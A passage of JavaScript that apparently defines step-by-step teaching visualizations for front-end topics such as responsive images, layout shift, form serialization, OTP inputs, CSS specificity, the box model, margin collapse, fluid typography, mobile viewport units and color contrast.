                    note: "Step 2: Style the small uppercase kicker via <code>p.eyebrow</code> so <code>&lt;h1&gt;</code> cleanly anchors the top of the heading hierarchy.",
                },
                {
                    stage: rowHTML("Step 3: Sequential Outline", [{ t: "<h1>Event-Driven Billing</h1> -> <h2>1. Idempotency Keys</h2>", c: "is-done" }]),
                    note: "Step 3: Step sequentially from <code>&lt;h1&gt;</code> to <code>&lt;h2&gt;</code> (<code>0</code> rank skips) and control <code>h2</code> pixel size in CSS.",
                },
                {
                    stage: panesHTML([
                        { title: "Landmarks Rotor (6)", items: [{ text: "banner / Primary navigation", cls: "is-done" }, { text: "main / article", cls: "is-done" }, { text: "Table of contents complementary", cls: "is-done" }] },
                        { title: "Headings Rotor", items: [{ text: "L1: Event-Driven Billing", cls: "is-done" }, { text: "L2: 1. Idempotency Keys", cls: "is-done" }] },
                    ]),
                    note: "<b>Conclusion.</b> Both sighted readers and assistive-tech rotors get an identical, crystal-clear mental map of the page.",
                },
            ]);
        },
    };

    VIZ["t04-responsive-media"] = {
        title: "Browser srcset + sizes Candidate Picker Across Mobile & Retina Laptop",
        legend: [["lg-act", "evaluating"], ["lg-done", "selected optimal file"], ["lg-out", "too small / skipped"]],
        options: [
            { value: "mobile-2x", label: "Mobile Phone (360px CSS, 2x DPR -> 800w)" },
            { value: "desktop-2x", label: "Retina Laptop (1440px CSS, 2x DPR -> 1600w)" },
        ],
        build(opt = "mobile-2x") {
            const vp = opt === "mobile-2x" ? 360 : 1440;
            const slot = vp >= 960 ? 720 : vp;
            const needed = slot * 2;
            return buildTraceFrames([
                {
                    stage: stackHTML(
                        rowHTML("Device Metrics", [{ t: `Viewport = ${vp} CSS px`, c: "is-act" }, { t: "devicePixelRatio = 2x", c: "is-act" }]),
                        rowHTML("HTML sizes", [{ t: "sizes='(min-width: 960px) 720px, 100vw'", c: "is-cmp" }])
                    ),
                    note: `Step 1: HTML Preload Scanner inspects <code>sizes</code> at <code>t = 0ms</code> before external stylesheets finish downloading.`,
                },
                {
                    stage: stackHTML(
                        rowHTML("Slot Match", [{ t: vp >= 960 ? "1440px >= 960px -> slot = 720 CSS px" : "360px < 960px -> slot = 100vw = 360 CSS px", c: "is-done" }]),
                        rowHTML("Target Pixels", [{ t: `${slot} CSS px * 2x DPR = ${needed} physical px`, c: "is-act" }])
                    ),
                    note: `Step 2: Matching <code>sizes</code> yields a <code>${slot}px</code> CSS slot; multiplying by <code>2x</code> DPR requires <code>${needed}</code> physical pixels.`,
                },
                {
                    stage: cellsHTML(
                        ["hero-400.avif (22KB)", "hero-800.avif (48KB)", "hero-1600.avif (165KB)"],
                        opt === "mobile-2x" ? { 0: "is-out", 1: "is-done", 2: "is-dim" } : { 0: "is-out", 1: "is-out", 2: "is-done" },
                        opt === "mobile-2x" ? { 0: "400 < 720", 1: "PICKED!", 2: "saved 117KB" } : { 0: "400 < 1440", 1: "800 < 1440", 2: "PICKED!" }
                    ),
                    note: opt === "mobile-2x"
                        ? "Step 3: Browser selects smallest candidate <code>&gt;= 720w</code> → downloads <code>hero-800.avif</code> (<code>48 KB</code>), saving <code>71%</code> mobile data!"
                        : "Step 3: Browser selects smallest candidate <code>&gt;= 1440w</code> → downloads <code>hero-1600.avif</code> for razor-sharp Retina display.",
                },
                {
                    stage: rowHTML("Aspect Reservation", [{ t: "width='1600' height='900' + CSS block-size: auto -> 0.00 CLS", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Accurate <code>srcset</code> + <code>sizes</code> picks optimal image bytes early while intrinsic <code>width</code>/<code>height</code> eliminates layout shift.",
                },
            ]);
        },
    };

    VIZ["q04-cls-hero-fix"] = {
        title: "Above-the-Fold Hero LCP & CLS: Unsized Lazy PNG vs Eager <picture>",
        legend: [["lg-out", "layout shift / LCP stall"], ["lg-done", "0.00 CLS + fast LCP"], ["lg-act", "fetching"]],
        options: [
            { value: "optimal", label: "Optimal: width/height + fetchpriority='high' AVIF" },
            { value: "baseline", label: "Baseline: Unsized loading='lazy' PNG (0.28 CLS)" },
        ],
        build(opt = "optimal") {
            if (opt === "baseline") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("t = 0ms (HTML Parse)", [{ t: "loading='lazy' BLOCKS Preload Scanner from queueing hero.png!", c: "is-out" }]),
                        note: "Step 1: Putting <code>loading=\"lazy\"</code> on an above-the-fold hero forces the browser to wait for CSSOM + first Layout before even starting the fetch!",
                    },
                    {
                        stage: layoutStageSVG(760, 130, "t = 180ms: First Paint (Missing width/height -> img height = 0px!)", [
                            { x: 40, y: 34, w: 680, h: 14, label: "<img> (0px collapsed height)", state: "n-out" },
                            { x: 40, y: 56, w: 680, h: 48, label: "Article Lead Paragraph (painted at y = 56px)", state: "n-act" },
                        ]),
                        note: "Step 2: With no <code>width</code>/<code>height</code> attributes, <code>&lt;img&gt;</code> collapses to <code>0px</code> tall while the user begins reading.",
                    },
                    {
                        stage: layoutStageSVG(760, 166, "t = 4100ms: 2.4MB PNG Arrives -> Shoves Text Down 202px Mid-Sentence!", [
                            { x: 40, y: 32, w: 680, h: 72, label: "2.4MB PNG Decoded (LCP = 4.1s!)", state: "n-out" },
                            { x: 40, y: 112, w: 680, h: 38, label: "Paragraph Jumped to y = 258px! (CLS = 0.28)", state: "n-out" },
                        ]),
                        note: "Step 3: Decoding the oversized PNG violently shifts the entire page downward.",
                    },
                    {
                        stage: rowHTML("Core Web Vitals", [{ t: "LCP = 4.1s (FAIL > 2.5s)", c: "is-out" }, { t: "CLS = 0.28 (FAIL > 0.10)", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Lazy-loading an unsized hero image simultaneously wrecks both LCP and CLS.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("t = 0ms (Preload Scanner)", [{ t: "Eager <picture> + fetchpriority='high' queues 48KB AVIF immediately!", c: "is-act" }]),
                    note: "Step 1: Keeping the hero eager with <code>fetchpriority=\"high\"</code> starts downloading <code>hero-800.avif</code> in parallel with CSS.",
                },
                {
                    stage: layoutStageSVG(760, 166, "t = 140ms: First Layout Reserves Exact 16:9 Frame (width=1600 height=900)", [
                        { x: 40, y: 32, w: 680, h: 72, label: "16:9 Empty Aspect Box Reserved (202px tall on 360px phone)", state: "n-act" },
                        { x: 40, y: 112, w: 680, h: 38, label: "Article Lead Paragraph Already at Final y = 258px!", state: "n-done" },
                    ]),
                    note: "Step 2: User-Agent CSS maps <code>width=\"1600\" height=\"900\"</code> to <code>aspect-ratio: 1600 / 900</code> before image bytes arrive.",
                },
                {
                    stage: layoutStageSVG(760, 166, "t = 820ms: 48KB AVIF Decodes Into Reserved Slot -> 0.00px Shift!", [
                        { x: 40, y: 32, w: 680, h: 72, label: "hero-800.avif Painted (LCP = 0.82s)", state: "n-done" },
                        { x: 40, y: 112, w: 680, h: 38, label: "Paragraph Unmoved (0.00px shift!)", state: "n-done" },
                    ]),
                    note: "Step 3: Decoded AVIF pixels fill the pre-sized box with zero reflow of surrounding elements.",
                },
                {
                    stage: rowHTML("Core Web Vitals", [{ t: "LCP = 0.82s (GOOD)", c: "is-done" }, { t: "CLS = 0.00 (PERFECT)", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Intrinsic <code>width</code>/<code>height</code>, AVIF/WebP <code>&lt;picture&gt;</code>, and <code>fetchpriority=\"high\"</code> eliminate image CLS and slash LCP.",
                },
            ]);
        },
    };

    VIZ["t05-form-lifecycle"] = {
        title: "HTML Form Control Serialization into FormData Payload",
        legend: [["lg-done", "serialized in payload"], ["lg-out", "omitted from payload"], ["lg-act", "inspecting control"]],
        build() {
            const controls = [
                { label: "name='email' val='ada@x.io'", ok: true, kv: "email=ada%40x.io", why: "has `name` and is enabled" },
                { label: "id='note' (NO name!)", ok: false, kv: "", why: "missing `name` attribute (id never submits!)" },
                { label: "name='plan' disabled", ok: false, kv: "", why: "`disabled` controls are excluded from FormData" },
                { label: "name='org' readonly", ok: true, kv: "org=Acme", why: "`readonly` controls ARE included in FormData" },
                { label: "checkbox 'tos' checked", ok: true, kv: "tos=yes", why: "checked checkbox serializes its value" },
            ];
            const frames = [];
            const payload = [];
            controls.forEach((c, idx) => {
                if (c.ok) payload.push(c.kv);
                const marks = {};
                for (let j = 0; j < idx; j++) marks[j] = controls[j].ok ? "is-done" : "is-out";
                marks[idx] = "is-active";
                frames.push({
                    stage: stackHTML(
                        cellsHTML(controls.map((x) => x.label), marks),
                        rowHTML("FormData", payload.length ? payload.map((p) => ({ t: p, c: "is-done" })) : [{ t: "(empty)", c: "is-ghost" }])
                    ),
                    note: `Control ${idx + 1}: <code>${esc(c.label)}</code> — ${esc(c.why)}.`,
                });
            });
            frames.push({
                stage: rowHTML("HTTP POST Body", [{ t: "email=ada%40x.io&org=Acme&tos=yes", c: "is-done" }]),
                note: "<b>Conclusion.</b> <code>id</code> links <code>&lt;label for&gt;</code> and ARIA; <code>name</code> drives submission; <code>disabled</code> omits values while <code>readonly</code> submits them.",
            });
            return frames;
        },
    };

    VIZ["q05-otp-form"] = {
        title: "6-Digit OTP Input: type='number' Pitfalls vs inputmode='numeric'",
        legend: [["lg-out", "corrupted / zoom bug"], ["lg-done", "leading zero + SMS autofill intact"], ["lg-act", "user interaction"]],
        options: [
            { value: "optimal", label: "Optimal: type='text' + inputmode='numeric' + 1rem" },
            { value: "number-bug", label: "Baseline: type='number' + 13px Font" },
        ],
        build(opt = "optimal") {
            if (opt === "number-bug") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("1. Tap Input (13px font)", [{ t: "iOS Safari forces jarring viewport auto-zoom (< 16px threshold)!", c: "is-out" }]),
                        note: "Step 1: Any input with <code>font-size &lt; 16px</code> triggers automatic iOS viewport zoom, shifting the Submit button off screen.",
                    },
                    {
                        stage: rowHTML("2. SMS Code '004819'", [{ t: "type='number' parses numeric 4819 -> leading '00' stripped on spinner/wheel!", c: "is-out" }]),
                        note: "Step 2: Accidental trackpad scroll while focused increments/decrements <code>type=\"number\"</code> and destroys leading zeros.",
                    },
                    {
                        stage: rowHTML("3. Placeholder Vanishes", [{ t: "No <label> -> once user types 1st digit, context label disappears!", c: "is-out" }]),
                        note: "Step 3: Relying on <code>placeholder</code> instead of <code>&lt;label&gt;</code> fails WCAG 3.3.2 Labels or Instructions.",
                    },
                    {
                        stage: rowHTML("4. Submit (missing name)", [{ t: "FormData = {} -> server receives empty body!", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Never use <code>type=\"number\"</code>, <code>&lt; 16px</code> fonts, or nameless placeholder-only inputs for OTP/ZIP/card fields.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("1. Persistent Label + Hint", [{ t: "<label for='otp-code'> + aria-describedby='otp-hint'", c: "is-done" }]),
                    note: "Step 1: Clicking the label focuses the input, and screen readers read both label and hint context.",
                },
                {
                    stage: rowHTML("2. Tap on Phone (1rem)", [{ t: "inputmode='numeric' summons 0-9 keypad; 1rem (16px) prevents iOS zoom!", c: "is-done" }]),
                    note: "Step 2: <code>type=\"text\" inputmode=\"numeric\"</code> gives a big numeric keypad with zero spinner arrows or scroll-wheel mutations.",
                },
                {
                    stage: rowHTML("3. SMS '004819' Arrives", [{ t: "autocomplete='one-time-code' fills '004819' with both leading zeros intact!", c: "is-done" }]),
                    note: "Step 3: OS SMS autofill populates <code>\"004819\"</code> cleanly and <code>pattern=\"[0-9]{6}\"</code> validates exact 6-digit length.",
                },
                {
                    stage: rowHTML("4. Submit Payload", [{ t: "otp=004819&cycle=monthly (<fieldset><legend> groups billing radios)", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>type=\"text\"</code> + <code>inputmode=\"numeric\"</code> + <code>autocomplete=\"one-time-code\"</code> + <code>1rem</code> font nails mobile OTP UX.",
                },
            ]);
        },
    };

    /* ======================================================================
       UNIT 2 — BASIC: CASCADE, BOX MODEL & VISUAL FOUNDATIONS (Topics 6–10)
       ====================================================================== */

    VIZ["t06-cascade-specificity"] = {
        title: "Cascade & Lexicographic Specificity Tuple (A, B, C) Resolution",
        legend: [["lg-act", "comparing column"], ["lg-done", "winning rule"], ["lg-out", "eliminated rule"]],
        build() {
            return buildTraceFrames([
                {
                    stage: dataGridHTML(
                        [
                            ["Matching Rule", "A (IDs)", "B (Class/Attr/Pseudo-C)", "C (Tag/Pseudo-E)"],
                            ["R1: nav ul li a", "0", "0", "4"],
                            ["R2: .nav .link.active", "0", "3", "0"],
                            ["R3: #top a", "1", "0", "1"],
                        ],
                        { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", "0,3": "is-head" }
                    ),
                    note: "Initial scene: Three unlayered normal Author rules target the same <code>&lt;a&gt;</code> element.",
                },
                {
                    stage: dataGridHTML(
                        [
                            ["Matching Rule", "A (IDs)", "B (Class/Attr/Pseudo-C)", "C (Tag/Pseudo-E)"],
                            ["R1: nav ul li a", "0", "0", "4"],
                            ["R2: .nav .link.active", "0", "3", "0"],
                            ["R3: #top a (WINS!)", "1", "0", "1"],
                        ],
                        { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", "0,3": "is-head", "1,1": "is-cmp", "2,1": "is-cmp", "3,1": "is-done" }
                    ),
                    note: "Step 1 (Column A — IDs): <code>1 &gt; 0</code> wins immediately! Even 99 chained classes <code>(0, 99, 0)</code> lose to <code>1</code> ID <code>(1, 0, 0)</code>.",
                },
                {
                    stage: rowHTML("Refactor (#top removed)", [{ t: "R1: (0, 0, 4) eliminated", c: "is-out" }, { t: "R2: .nav .link.active (0, 3, 0) WINS Column B!", c: "is-done" }]),
                    note: "Step 2 (Column B): With zero IDs, <code>3</code> classes beat <code>4</code> element tags because Column B compares before Column C.",
                },
                {
                    stage: rowHTML("Zero-Specificity :where()", [{ t: ":where(#top .nav .link) -> (0, 0, 0)!", c: "is-cmp" }, { t: ".link -> (0, 1, 0) overrides effortlessly", c: "is-done" }]),
                    note: "Step 3: Wrapping reset/default rules in <code>:where(...)</code> zeroes their specificity to <code>(0, 0, 0)</code>.",
                },
                {
                    stage: rowHTML("Exact Tie (0, 2, 0)", [{ t: ".link:hover (line 10)", c: "is-out" }, { t: ".link:active (line 16) -> LATER SOURCE ORDER WINS!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Cascade resolves Origin → <code>@layer</code> → Specificity <code>(A, B, C)</code> → Source Order deterministically.",
                },
            ]);
        },
    };

    VIZ["q06-specificity-fix"] = {
        title: "Fixing Specificity Debt: #header Chain + !important vs Flat Classes",
        legend: [["lg-out", "specificity debt"], ["lg-done", "clean (0,1,0) -> (0,2,0)"], ["lg-act", "refactoring"]],
        options: [
            { value: "flat", label: "Optimal: .nav-link (0,1,0) + [aria-current] (0,2,0)" },
            { value: "legacy", label: "Baseline: #header Chain (1,1,4) + !important" },
        ],
        build(opt = "flat") {
            if (opt === "legacy") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Legacy Rule", [{ t: "#header nav ul li a.nav-link { color: #94a3b8 } -> (1, 1, 4)", c: "is-act" }]),
                        note: "Step 1: Legacy CSS styled via <code>#header</code> plus 4 nested tag names, locking base color at <code>(1, 1, 4)</code>.",
                    },
                    {
                        stage: rowHTML("Modifier Attempt", [{ t: ".is-active { color: #2dd4bf } -> (0, 1, 0) LOSES to (1, 1, 4)!", c: "is-out" }]),
                        note: "Step 2: Adding <code>.is-active</code> in HTML has zero visual effect — the active link remains dull grey!",
                    },
                    {
                        stage: rowHTML("Panic Band-Aid", [{ t: ".is-active { color: #2dd4bf !important }", c: "is-out" }]),
                        note: "Step 3: Developer reaches for <code>!important</code>, jumping into the Author <code>!important</code> origin.",
                    },
                    {
                        stage: rowHTML("Fallout", [{ t: "Future .is-disabled or dark-theme rules now ALSO require !important!", c: "is-out" }]),
                        note: "<b>Conclusion.</b> One <code>#id</code> selector in component CSS triggers an endless <code>!important</code> escalation war.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("Step 1: Retire #id in CSS", [{ t: "Keep id='header' for HTML anchors only; write .nav-link -> (0, 1, 0)", c: "is-act" }]),
                    note: "Step 1: Flatten base styling to a single class <code>.nav-link</code> at <code>(0, 1, 0)</code>.",
                },
                {
                    stage: rowHTML("Step 2: Semantic State Hook", [{ t: ".nav-link[aria-current='page'] -> (0, 2, 0)", c: "is-done" }]),
                    note: "Step 2: Style <code>.nav-link[aria-current=\"page\"]</code> at <code>(0, 2, 0)</code> — beating <code>(0, 1, 0)</code> cleanly!",
                },
                {
                    stage: rowHTML("Step 3: A11y Bonus", [{ t: "Developers cannot get teal active tab WITHOUT setting aria-current='page'!", c: "is-done" }]),
                    note: "Step 3: Coupling visual active styling to the semantic ARIA attribute prevents forgotten screen-reader state.",
                },
                {
                    stage: rowHTML("Verified Audit", [{ t: "0 IDs in CSS", c: "is-done" }, { t: "0 !important", c: "is-done" }, { t: "Easy theme overrides", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Flat <code>(0, 1, 0)</code> base classes paired with <code>(0, 2, 0)</code> state selectors keep your cascade effortless to maintain.",
                },
            ]);
        },
    };

    VIZ["t07-box-model"] = {
        title: "CSS Box Model: content-box (344px) vs border-box (300px) & Margin Collapse",
        legend: [["lg-act", "content area"], ["lg-cmp", "padding + border"], ["lg-done", "locked 300px border-box"], ["lg-out", "344px overflow"]],
        options: [
            { value: "border-box", label: "box-sizing: border-box (300px Outer Locked)" },
            { value: "content-box", label: "box-sizing: content-box (344px Inflation!)" },
        ],
        build(opt = "border-box") {
            if (opt === "content-box") {
                return buildTraceFrames([
                    {
                        stage: layoutStageSVG(760, 136, "300px Parent Slot | Child declares width: 300px (default content-box)", [
                            { x: 200, y: 42, w: 300, h: 52, label: "Content = 300px", state: "n-act" },
                        ]),
                        note: "Step 1: Under CSS's legacy <code>content-box</code> default, <code>width: 300px</code> measures ONLY the inner content box.",
                    },
                    {
                        stage: layoutStageSVG(760, 136, "Add padding: 20px -> Outer Width Jumps to 340px!", [
                            { x: 180, y: 36, w: 340, h: 64, label: "20px + 300px + 20px = 340px", state: "n-cmp" },
                        ]),
                        note: "Step 2: Adding <code>padding: 20px</code> expands outward, pushing width to <code>340px</code>.",
                    },
                    {
                        stage: layoutStageSVG(760, 136, "Add border: 2px solid -> Outer Width Jumps to 344px (OVERFLOWS 300px Parent!)", [
                            { x: 178, y: 34, w: 344, h: 68, label: "2 + 20 + 300 + 20 + 2 = 344px (+44px overflow!)", state: "n-out" },
                        ]),
                        note: "Step 3: Adding a <code>2px</code> border pushes total outer width to <code>344px</code>, blowing past the <code>300px</code> parent!",
                    },
                    {
                        stage: rowHTML("width: 100% trap", [{ t: "input { width: 100%; padding: 12px } overflows form by +24px!", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Always reset <code>*, *::before, *::after { box-sizing: border-box; }</code> so padding never causes unexpected overflow.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: layoutStageSVG(760, 136, "300px Parent Slot | box-sizing: border-box; width: 300px", [
                        { x: 200, y: 34, w: 300, h: 68, label: "Outer Border-Box Locked at 300px", state: "n-done" },
                    ]),
                    note: "Step 1: <code>box-sizing: border-box</code> locks the outer border-to-border width at exactly <code>300px</code>.",
                },
                {
                    stage: layoutStageSVG(760, 140, "Add padding: 20px + border: 2px -> Absorbed Inward (Content = 256px)", [
                        { x: 200, y: 34, w: 300, h: 72, label: "", state: "n-cmp", sub: "Outer stays exact 300px!" },
                        { x: 222, y: 46, w: 256, h: 46, label: "Content = 256px", state: "n-done" },
                    ]),
                    note: "Step 2: Changing padding or border thickness adjusts inner content width (<code>256px</code>) while outer geometry stays rock-steady.",
                },
                {
                    stage: rowHTML("Vertical Margin Collapse", [{ t: "p (mb: 24px) + h2 (mt: 40px) -> max(24px, 40px) = 40px gap in Block Flow", c: "is-cmp" }]),
                    note: "Step 3: Adjacent vertical block margins collapse to <code>max(24, 40) = 40px</code> (horizontal margins and Flex/Grid margins never collapse).",
                },
                {
                    stage: rowHTML("Focus Ring Without Reflow", [{ t: "outline: 2px solid #38bdf8; outline-offset: 2px -> 0px layout impact!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>border-box</code> locks outer box dimensions, while <code>outline</code> draws focus rings outside the box with zero layout shift.",
                },
            ]);
        },
    };

    VIZ["q07-margin-collapse-leak"] = {
        title: "Parent-Child Top Margin Leak vs display: flow-root Containment",
        legend: [["lg-out", "leaked 24px gap outside hero"], ["lg-done", "contained BFC + unclipped"]],
        options: [
            { value: "flow-root", label: "Optimal: display: flow-root + Container Padding" },
            { value: "leak", label: "Baseline: Borderless Block Parent (24px White Gap!)" },
        ],
        build(opt = "flow-root") {
            if (opt === "leak") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Markup", [{ t: "<section class='hero'> (border:0, padding:0) -> <h1 style='margin-top:24px'>", c: "is-act" }]),
                        note: "Initial scene: Dark <code>.hero</code> banner has no top border or top padding between its top edge and child <code>&lt;h1&gt;</code>.",
                    },
                    {
                        stage: layoutStageSVG(760, 150, "Viewport Top (y = 0) -> Child Margin Escapes Outside Parent!", [
                            { x: 40, y: 30, w: 680, h: 24, label: "24px WHITE STRIPE ABOVE .hero!", state: "n-out" },
                            { x: 40, y: 56, w: 680, h: 74, label: "section.hero pushed down to offsetTop = 24px!", state: "n-cmp" },
                        ]),
                        note: "Step 1: Per CSS2.1 margin-collapsing rules, first-child <code>margin-top: 24px</code> merges with <code>.hero</code>'s outer top margin!",
                    },
                    {
                        stage: rowHTML("Flawed Fix", [{ t: ".hero { overflow: hidden } stops leak, BUT clips child dropdown menus!", c: "is-out" }]),
                        note: "Step 2: Using <code>overflow: hidden</code> just for BFC side effects slices off any protruding popover or shadow.",
                    },
                    {
                        stage: rowHTML("diagnosis", [{ t: "Uncontained normal-flow parent has no top fence against child margin collapse", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Use <code>display: flow-root</code> (or explicit container padding) instead of uncontained child margins.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("Step 1: Lossless BFC", [{ t: ".hero-clean { display: flow-root }", c: "is-act" }]),
                    note: "Step 1: <code>display: flow-root</code> creates a dedicated Block Formatting Context with zero scroll or clipping side effects.",
                },
                {
                    stage: rowHTML("Step 2: Container Rhythm", [{ t: "padding-block: 48px; .hero-clean > :first-child { margin-block-start: 0 }", c: "is-act" }]),
                    note: "Step 2: Let the container own its inner <code>48px</code> vertical padding and zero out leading child margin.",
                },
                {
                    stage: layoutStageSVG(760, 150, "Viewport Top (y = 0) -> Flush Dark Hero Banner!", [
                        { x: 40, y: 28, w: 680, h: 104, label: "section.hero-clean flush at y = 0 (offsetTop = 0px)", state: "n-done" },
                        { x: 70, y: 60, w: 620, h: 42, label: "<h1>Zero-Trust Mesh</h1>", state: "n-act" },
                    ]),
                    note: "Step 3: <code>.hero-clean</code> sits flush at <code>y = 0</code> with dark background filling the entire <code>48px</code> space above <code>&lt;h1&gt;</code>.",
                },
                {
                    stage: rowHTML("Verified", [{ t: "0px margin leak", c: "is-done" }, { t: "0 clipped popovers", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>display: flow-root</code> is the purpose-built modern replacement for clearfix and margin-containment hacks.",
                },
            ]);
        },
    };

    VIZ["t08-fluid-clamp"] = {
        title: "Fluid Sizing Curve: clamp(1rem, 2vw + 0.625rem, 1.75rem) Across Viewports",
        legend: [["lg-cmp", "clamped at floor/ceiling"], ["lg-act", "fluid linear ramp"], ["lg-done", "200% zoom accessible"]],
        build() {
            const vws = [280, 320, 560, 750, 900, 1200, 1600];
            const evalPx = (vw) => Number(Math.max(16, Math.min(0.02 * vw + 10, 28)).toFixed(1));
            const vals = vws.map(evalPx);
            return buildTraceFrames([
                {
                    stage: stackHTML(
                        barsHTML(vals.map((v) => Math.round(v * 10)), { 0: "is-cmp" }),
                        cellsHTML(vws.map((w, i) => `${w}->${vals[i]}px`), { 0: "is-cmp" }, { 0: "MIN 16px" })
                    ),
                    note: "At <code>280px</code> narrow screen: <code>2vw + 10px = 15.6px</code> clamps cleanly at the <code>1rem (16px)</code> readability floor.",
                },
                {
                    stage: stackHTML(
                        barsHTML(vals.map((v) => Math.round(v * 10)), { 1: "is-act", 2: "is-act", 3: "is-act", 4: "is-act" }),
                        cellsHTML(vws.map((w, i) => `${w}->${vals[i]}px`), { 1: "is-active", 2: "is-active", 3: "is-active", 4: "is-active" }, { 3: "25px" })
                    ),
                    note: "From <code>320px</code> through <code>900px</code>, typography interpolates linearly (<code>16.4px → 21.2px → 25px → 28px</code>) without abrupt steps.",
                },
                {
                    stage: stackHTML(
                        barsHTML(vals.map((v) => Math.round(v * 10)), { 5: "is-cmp", 6: "is-cmp" }),
                        cellsHTML(vws.map((w, i) => `${w}->${vals[i]}px`), { 5: "is-cmp", 6: "is-cmp" }, { 5: "MAX 28px", 6: "MAX 28px" })
                    ),
                    note: "Beyond <code>900px</code> up to 4K monitors, <code>clamp()</code> caps growth at <code>1.75rem (28px)</code> so headings never balloon.",
                },
                {
                    stage: rowHTML("200% Browser Zoom Check", [{ t: "0.625rem + rem bounds scale up with user zoom -> Passes WCAG 1.4.4!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Always include a <code>rem</code> term inside <code>clamp()</code> (never pure <code>font-size: 4vw</code>) so user zoom works reliably.",
                },
            ]);
        },
    };

    VIZ["q08-viewport-dvh"] = {
        title: "Mobile Viewport Height: Classic 100vh Cutoff vs Dynamic 100dvh",
        legend: [["lg-out", "clipped behind URL bar"], ["lg-done", "flush visible composer"], ["lg-act", "adapting"]],
        options: [
            { value: "dvh", label: "Optimal: 100vh Fallback -> 100dvh + safe-area" },
            { value: "vh", label: "Baseline: height: 100vh (Bottom Bar Clipped!)" },
        ],
        build(opt = "dvh") {
            if (opt === "vh") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Initial Mobile Load", [{ t: "Visible screen = 660px | Browser URL bar = 68px | 100vh = 728px!", c: "is-act" }]),
                        note: "Step 1: Mobile browsers define <code>100vh</code> equal to <code>100lvh</code> (retracted URL bar height = <code>728px</code>).",
                    },
                    {
                        stage: layoutStageSVG(760, 168, "100vh Shell Overflows Visible 660px Screen by +68px!", [
                            { x: 180, y: 26, w: 400, h: 70, label: ".messages (flex: 1)", state: "n-idle" },
                            { x: 180, y: 100, w: 400, h: 32, label: "Browser URL Bar Covers y: 660..728", state: "n-cmp" },
                            { x: 180, y: 118, w: 400, h: 32, label: ".composer CLIPPED OFF SCREEN!", state: "n-out" },
                        ]),
                        note: "Step 2: The bottom <code>.composer</code> input sits at <code>y = 676..728px</code> — completely hidden behind browser chrome!",
                    },
                    {
                        stage: rowHTML("UX Failure", [{ t: "New visitors cannot see or tap the chat message box!", c: "is-out" }]),
                        note: "Step 3: Because inner <code>.messages</code> captures scroll events, outer browser chrome never even retracts.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Cascade block-size: 100vh; block-size: 100dvh;", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Replace standalone <code>100vh</code> on full-height mobile shells with dynamic <code>100dvh</code>.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("Cascaded Declaration", [{ t: "block-size: 100vh;", c: "is-cmp" }, { t: "block-size: 100dvh; (wins on modern engines!)", c: "is-act" }]),
                    note: "Step 1: Declare <code>100vh</code> first for ancient WebViews and override immediately with <code>100dvh</code>.",
                },
                {
                    stage: layoutStageSVG(760, 168, "URL Bar Expanded: 100dvh = 660px -> Composer Visible Immediately!", [
                        { x: 180, y: 26, w: 400, h: 58, label: ".messages (flex: 1; min-block-size: 0)", state: "n-act" },
                        { x: 180, y: 88, w: 400, h: 32, label: ".composer VISIBLE FLUSH ABOVE TOOLBAR!", state: "n-done" },
                        { x: 180, y: 124, w: 400, h: 28, label: "Browser URL Bar (68px)", state: "n-idle" },
                    ]),
                    note: "Step 2: On initial load, <code>100dvh</code> measures <code>660px</code> so the composer sits cleanly above the visible URL bar.",
                },
                {
                    stage: layoutStageSVG(760, 168, "URL Bar Retracted: 100dvh Smoothly Grows to 728px", [
                        { x: 180, y: 26, w: 400, h: 86, label: ".messages grows +68px", state: "n-done" },
                        { x: 180, y: 116, w: 400, h: 34, label: ".composer + env(safe-area-inset-bottom)", state: "n-done" },
                    ]),
                    note: "Step 3: When chrome retracts, <code>100dvh</code> expands smoothly and <code>env(safe-area-inset-bottom)</code> clears home-gesture bars.",
                },
                {
                    stage: rowHTML("Verified", [{ t: "0 clipped inputs on iOS Safari & Chrome Android", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>100dvh</code> + <code>min-block-size: 0</code> on scroll panes + <code>safe-area-inset-bottom</code> solves mobile app shells cleanly.",
                },
            ]);
        },
    };

    VIZ["t09-color-contrast-elevation"] = {
        title: "WCAG Contrast Ratios & Dark-Surface Elevation Layering",
        legend: [["lg-out", "fails WCAG AA (< 4.5:1)"], ["lg-done", "passes WCAG AA (>= 4.5:1)"], ["lg-act", "elevation cue"]],
        build() {
            return buildTraceFrames([
                {
                    stage: dataGridHTML(
                        [
                            ["Foreground on #0f172a", "Luminance", "Contrast", "WCAG AA (4.5:1)"],
                            ["#475569 (slate-600)", "0.089", "2.36 : 1", "FAIL"],
                            ["#94a3b8 (slate-400)", "0.352", "6.96 : 1", "PASS AA"],
                            ["#f8fafc (slate-50)", "0.956", "17.4 : 1", "PASS AAA"],
                        ],
                        { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", "0,3": "is-head", "1,3": "is-act", "2,3": "is-done", "3,3": "is-done" }
                    ),
                    note: "Step 1: Measure relative luminance contrast — <code>#94a3b8</code> reaches <code>6.96:1</code> on <code>#0f172a</code> while <code>#475569</code> fails at <code>2.36:1</code>.",
                },
                {
                    stage: rowHTML("Dark Depth Cue 1 & 2", [
